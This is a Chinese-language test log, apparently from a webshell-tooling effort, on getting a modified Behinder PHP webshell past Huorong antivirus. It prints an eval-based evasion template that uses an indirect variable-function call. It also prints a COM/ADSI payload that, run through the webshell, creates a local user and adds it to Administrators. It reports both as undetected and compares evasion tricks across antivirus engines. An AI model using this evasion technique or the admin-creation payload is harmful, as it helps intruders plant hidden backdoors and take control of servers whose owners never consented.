# 火绒安全软件 — PHP 免杀实测报告

> 测试日期：2026-11-16 ~ 11-17　|　结论：**静态免杀 ✅（换执行器后）/ 协议连通 ✅ / webshell 建号 ✅ 成功标准达成 / 火绒行为层未拦 COM/ADSI**

## 1. 测试环境

| 项 | 值 |
|---|---|
| 虚机 | vmctrl-vm2 = 192.168.142.138，DESKTOP-EJU536H（Win10 专业版） |
| 杀软 | **火绒安全软件**（SecurityCenter2 state=266240，主防开启）+ Windows Defender（state=393472，被动） |
| 火绒版本 | HipsTray.exe 6,0,0,0；服务 HipsDaemon / HRWSCCtrl 均 Running |
| Web | phpstudy：Apache 2.4.39（服务方式 Apache2.4 启动）+ PHP 7.3.4（fcgid），`display_errors=On`；COM 扩展 php_com_dotnet.dll 已追加启用 |
| 防火墙 | 需显式 `netsh advfirewall firewall add rule name="Apache80" dir=in action=allow protocol=TCP localport=80`（本机 GET 200 但宿主机不通的根因） |

## 2. 静态查杀实测（第一轮：全灭）

**方法学要点（重要）**：`vm_push_file` 走 iwr 下载通道，写入的文件会**立即消失**，易误判为"火绒秒杀"。改用 **vm2 本机 PowerShell 直接 Set-Content 写入**（不经下载通道）+ 纯文本金丝雀对照，才拿到真实结论。

| 文件 | 内容 | 30 秒后 |
|---|---|---|
| 纯文本金丝雀 | `hello` | ✅ 存活 |
| `hr_orig.php` | 冰蝎原版 shell.php（520B） | ❌ 隔离 |
| `hr_free.php` | 生成器默认免杀版（invoke 类 + chr 密钥 + 拆分串，553B） | ❌ 隔离 |

隔离区实证：`C:\ProgramData\Huorong\Sysdiag\quarantine` 出现 2 个 `YPPY` 头新条目（569B/536B，与样本一一对应）→ **火绒静态查杀实锤**。日志（hipsdaemon.log / HipsMain.log）为私有编码，报毒名未取到（需界面人工查看隔离区）。

**与 360 的关键差异**：360 放行 invoke 类免杀版，**火绒把原版和免杀版全灭** —— 火绒静态引擎识别变形后的 PHP webshell 语义（疑 QVM/模拟执行），360 那套 `chr密钥+拆分串+invoke类` 组合在火绒失效。

## 3. 变形迭代：换执行器突破静态层 ✅

**消融分析**：两版被杀样本的执行器**相同**（`__invoke` 类 + `eval` + `call_user_func`），密钥隐藏/垃圾代码都不同——推断火绒盯的是 **call_user_func / __invoke 语义组合**。

**生成器升级**：PHP Tab 新增第 4 个执行器「**变量函数间接调用（抗语义查杀·火绒轮）**」：
```php
function omxpcoww2($qddh){eval($qddh."");}   // 普通命名函数（非类、非 __invoke）
$ifhfhal='omx'.'pcoww'.'2';                  // 函数名字符串拆分
$ifhfhal($efdxbh);                            // 变量函数直接调用，无 call_user_func
```
- 生成器源码：`work/decompiled-src/.../FreeShellPaneController.java`（invoker==3 分支）
- 样本：`D:\冰蝎二开\downloads\fresh\sample12_php_varfunc.php`（GenSamples 已加入批量生成）
- 改模板后按纪律跑本地 PONG 冒烟（router.php 加 /s12 路由）→ `[PASS] 变量函数执行器链路通`

**火绒落盘复测（第二轮）**：
| 文件 | 35 秒后 | 隔离区新增 |
|---|---|---|
| 金丝雀 canary2.txt | ✅ 存活 | 0 |
| **hr_varfunc.php（sample12，1017B）** | ✅ **存活** | **0** |

→ **静态免杀突破**：去掉 `__invoke`/`call_user_func` 语义组合后火绒放行。

## 4. 功能连通 ✅

1. php.ini 追加 `extension=php_com_dotnet.dll`（COM 扩展，为建号准备）
2. **Apache 必须用服务方式启动**：`httpd.exe -k install -n Apache2.4` + `Start-Service`。用 `Start-Process` 起的 httpd 会在 WinRS 会话结束时被带走（日志显示正常启动但进程随后归零）
3. 防火墙放行 80 入站（本机 GET 200 后宿主机仍 resp=false 的根因）
4. 协议级连通：AES-128-CBC 全零 IV + base64 + `func|params` 发包 → 回显 **PONG_HR_7830** `[PASS]`

## 5. webshell 建号（成功标准项）✅

**载荷**：通过 hr_varfunc.php 的 eval 通道执行 COM/ADSI（不落子进程、不碰 net.exe）：
```php
$h=gethostname();
$x=new COM("WinNT://$h");
$u=$x->Create("user","t_hr"); $u->SetPassword("Test1234!"); $u->SetInfo();
$g=new COM("WinNT://$h/Administrators,group");
$g->Add("WinNT://$h/t_hr,user"); $g->SetInfo();
```
客户端：`D:\webshell_samples\hr_adduser_client.php`（把代码作为 params 送进 eval）。

**回显**：`USER-CREATED GROUP-ADDED`

**独立验证**：
| 检查 | 结果 |
|---|---|
| t_hr 存在 | ✅ True |
| t_hr 在 Administrators 组 | ✅ True（成员清单确认） |
| 火绒隔离区近 8 分钟新增 | **0**（行为层未拦 COM/ADSI） |
| hr_varfunc.php 文件 | ✅ 存活 |

→ **成功标准达成**：火绒环境下通过 webshell 完成添加用户并入管理员组，全程无阻断、无弹窗记录。

## 6. 三引擎检测模型对比（阶段性）

| 引擎 | 静态特征源 | 有效免杀变形 | 行为层（建号） |
|---|---|---|---|
| 360 | sun.misc / 链式签名 / 云端学习 | 语句拆分 + java.util.Base64 + 全反射 + 断云 | COM/ADSI 放行；JNA NetUserAdd 被 API 钩子拦 |
| **火绒** | **call_user_func / __invoke 语义组合**（疑 QVM） | **变量函数间接调用**（普通命名函数 + 拆分函数名字符串） | **COM/ADSI 放行**（无命令行防火墙） |
| 卡巴斯基 | 待测（HEUR 待记录） | 待测 | 待测 |

## 7. 运维教训（累计）

1. `vm_push_file`（iwr 下载）写入即消失 ≠ 杀软查杀；**必须本机写入 + 金丝雀对照**才能定性
2. vm2 的 Tools 通道（vmrun -gu len）报"未找到文件"，改用 PowerShell Remoting 直写
3. `vm_power start` 超时但虚机**实际已开机**——用 vm_status 复核，别重复 start
4. Apache 必须服务方式启动（会话内 Start-Process 会被带走）；本机通但宿主机不通先查防火墙 80 入站
5. 改模板必须跑真实协议回放（360 轮 '+' 拼接 bug 的教训），本轮已执行

## 8. 遗留与下一步

- [ ] 火绒报毒名（界面人工查看隔离区，第一轮两个条目）
- [ ] 火绒 JSP 轮：装 JRE+Tomcat，验证全反射模板在火绒的泛化性
- [ ] 火绒 ASPX/CSharp 轮：装 IIS
- [ ] 火绒轮总结（命令行防火墙有无、API 层差异；企业版 Hips 主防强于个人版）

## 9. A 线五引擎验证 — 火绒层 ✅（2026-11-19）

变体 `a_round2_form.php`（纯密码学壳，D盾 0 条目 + 河马未检出，同文件闭环）：

- [x] **火绒实时防护落盘存活 ✅**（隔离先行 OUT53=False；65s+ 存活；MD5 914F5EA693EFDBF936C056292C15A442 宿主/虚机一致）——证据：q21
- [x] **协议连通 PONG PASS ✅**（kaba2 form 模式，PHP CLI server 8085 承载，Start-Process 启动）
- [x] **webshell 建号 ✅ 成功标准达成**：COM/ADSI 建 **t_hra2** 入 Administrators（首次 SetInfo 响应包丢失但完成；幂等重试 U-EXISTS + GROUP-ADDED 机器名路径一次通过）——独立验证 `Get-LocalGroupMember Administrators` 含 `DESKTOP-EJU536H\t_hra2 [Local]`——证据：q23
- 备注：vm2 为 vm1 的克隆（机器名同为 DESKTOP-EJU536H），ADSI 机器名路径恰好可用。⚠️ **证据订正（2026-11-19 复核）**：q23 里 `USER=NOT-FOUND` **并非 cmdlet 怪癖**——独立验证脚本 `work\dshield\q_member.ps1` 的 `-Name` 硬编码为 `t_360a2`（360 轮用户名），复用到 vm2 时查的是错误名字，与目标用户 t_hra2 无关，不构成反证。**t_hra2 建号成功的真实证据链**：① 载荷回显 `N1;CN=DESKTOP-EJU536H;U-EXISTS;GROUP-ADDED;END`（首次 adduser 响应包丢失但已建号，幂等重试报"已存在"）② `Get-LocalGroupMember Administrators` 含 `DESKTOP-EJU536H\t_hra2 [Local]`（q23）。同理 q29（KES/t_ksa2）的 USER=NOT-FOUND 也是同一脚本复用所致，其建号证据为回显 `U-CREATED;GROUP-ADDED;END` + 组员 `DESKTOP-2ABIUPI\t_ksa2 [Local]`。
